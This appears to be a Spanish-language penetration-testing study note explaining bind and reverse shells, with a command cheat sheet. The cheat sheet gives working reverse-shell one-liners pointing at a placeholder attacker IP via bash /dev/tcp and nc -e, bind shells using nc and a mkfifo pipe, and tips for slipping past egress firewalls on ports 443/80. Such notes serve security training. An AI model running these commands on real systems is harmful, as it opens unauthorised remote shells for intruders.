---
tags:
  - shells
  - nixshells
---
## Conceptos Clave (TL;DR)

* Una shell es el canal por el que enviamos comandos a un sistema; en explotación se consigue redirigiendo los flujos estándar (STDIN/STDOUT/STDERR) a través de la red.
* **Bind shell**: la víctima **abre un puerto** y escucha; el atacante se conecta a él. Requiere que el puerto sea alcanzable (sin NAT/firewall que lo bloquee entrante).
* **Reverse shell**: la víctima **se conecta de vuelta** al atacante, que escucha en un listener. Evade NAT/firewalls de entrada y es la opción por defecto en la mayoría de escenarios.
* La elección depende de la red: reverse si la víctima está tras NAT/firewall (lo habitual); bind si no podemos recibir conexiones entrantes pero sí alcanzar un puerto de la víctima.

## Herramientas Clave

* **nc / ncat / socat**: Para abrir listeners y conexiones.
* **bash / python / powershell**: Para construir la shell en el lado víctima.

## Metodología Paso a Paso

### Fase 1: Entender los flujos
La shell redirige STDIN (entrada de comandos), STDOUT (salida) y STDERR (errores) a través de un socket TCP.

### Fase 2: Elegir bind vs reverse
Según la topología de red: reverse (víctima→atacante) para atravesar NAT/firewall; bind (atacante→víctima) si la víctima expone un puerto y no podemos recibir conexiones.

### Fase 3: Montar listener y disparar
Levantar el listener en el extremo que escucha y ejecutar el one-liner de shell en la víctima.

## Cheat Sheet de Comandos

```bash
# ---------- REVERSE SHELL ----------
# Atacante (listener):
nc -lvnp 443

# Víctima (se conecta de vuelta):
bash -i >& /dev/tcp/<ATTACKER_IP>/443 0>&1
nc <ATTACKER_IP> 443 -e /bin/bash
# PowerShell reverse (Windows):
#   powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<IP>',443);..."

# ---------- BIND SHELL ----------
# Víctima (abre puerto y sirve shell):
nc -lvnp 4444 -e /bin/bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -lvnp 4444 >/tmp/f

# Atacante (se conecta):
nc <VICTIM_IP> 4444
```

## "Gotchas" y Troubleshooting

* **Reverse por defecto**: La mayoría de objetivos están tras NAT/firewall que bloquea entrantes pero permite salientes; por eso la reverse shell es la opción habitual.
* **Puertos "benditos"**: Usar 443/80 para la reverse suele atravesar firewalls de egress que solo permiten web.
* **`-e` no siempre disponible**: Muchas versiones de `nc` (OpenBSD) no tienen `-e`; usar el truco del FIFO (`mkfifo`) o `/dev/tcp` de bash.
* **Shell no interactiva**: Tras obtener la shell, estabilizarla (ver nota de *Interactive Shells*: `python3 -c 'pty.spawn'`, `stty raw -echo`).
